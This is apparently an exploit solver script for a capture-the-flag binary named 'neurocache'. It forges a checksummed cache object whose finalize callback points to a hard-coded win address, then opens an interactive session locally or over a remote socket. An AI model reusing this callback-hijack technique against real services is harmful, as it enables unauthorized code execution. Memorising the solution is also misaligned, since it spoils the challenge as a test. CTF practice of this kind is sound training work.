#!/usr/bin/env python3
import argparse
from pathlib import Path
import select
import socket
import struct
import subprocess
import sys

DEFAULT_HOST = 'localhost'
DEFAULT_PORT = 1337

ROOT = Path(__file__).resolve().parents[1]
BIN = ROOT / 'challenge' / 'neurocache'
WIN = 0x401336


class Tube:
    def __init__(self, reader, writer, fd):
        self.reader = reader
        self.writer = writer
        self.fd = fd
        self.buffer = b''

    def recvuntil(self, marker):
        while marker not in self.buffer:
            block = self.reader(4096)
            if not block:
                raise EOFError(f'target closed before {marker!r}')
            self.buffer += block
        end = self.buffer.index(marker) + len(marker)
        result, self.buffer = self.buffer[:end], self.buffer[end:]
        return result

    def sendline(self, data):
        self.writer(data + b'\n')

    def interactive(self):
        if self.buffer:
            sys.stdout.buffer.write(self.buffer)
            sys.stdout.buffer.flush()
            self.buffer = b''
        while True:
            readable, _, _ = select.select([self.fd, sys.stdin], [], [])
            if self.fd in readable:
                block = self.reader(4096)
                if not block:
                    return
                sys.stdout.buffer.write(block)
                sys.stdout.buffer.flush()
            if sys.stdin in readable:
                data = sys.stdin.buffer.read1(4096)
                if not data:
                    return
                self.writer(data)

def parse_args():
    parser = argparse.ArgumentParser()
    parser.add_argument('--remote', metavar='HOST:PORT', help='Connect to a remote service')
    parser.add_argument('--url', help='Optional URL adapter for HTTP-based variants')
    return parser.parse_args()


def checksum(data):
    """Match the target's 32-bit running-sum checksum."""
    total = folded = 0
    for byte in data:
        total = (total + byte) & 0xffffffff
        folded = (folded + total) & 0xffffffff
    return (folded << 32) | total


def make_chunk():
    """Forge the cache object that continue() accepts and finalizes."""
    chunk = bytearray(0x48)
    chunk[0:8] = struct.pack('<Q', 0xEB000001)  # cosmetic magic displayed by continue()
    chunk[8:16] = struct.pack('<Q', 32)         # cosmetic token count
    chunk[0x20:0x40] = b'A' * 0x20
    chunk[0x10:0x18] = struct.pack('<Q', checksum(chunk[0x20:0x40]))
    chunk[0x40:0x48] = struct.pack('<Q', WIN)   # finalize callback
    return bytes(chunk)

def solve(options):
    if options.remote:
        host, port = options.remote.rsplit(':', 1)
        sock = socket.create_connection((host, int(port)))
        r = Tube(sock.recv, sock.sendall, sock.fileno())
    else:
        proc = subprocess.Popen([str(BIN)], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
        if proc.stdin is None or proc.stdout is None:
            raise RuntimeError('could not create local target pipes')
        r = Tube(proc.stdout.read1, lambda data: (proc.stdin.write(data), proc.stdin.flush()), proc.stdout.fileno())

    r.recvuntil(b"commands.\n")
    r.sendline(b'prompt 32 ' + make_chunk().hex().encode())
    r.recvuntil(b'wrote 72 bytes\n')
    r.sendline(b'continue')
    r.recvuntil(b'[win] neurocache privileged path online\n')
    r.interactive()

if __name__ == '__main__':
    solve(parse_args())
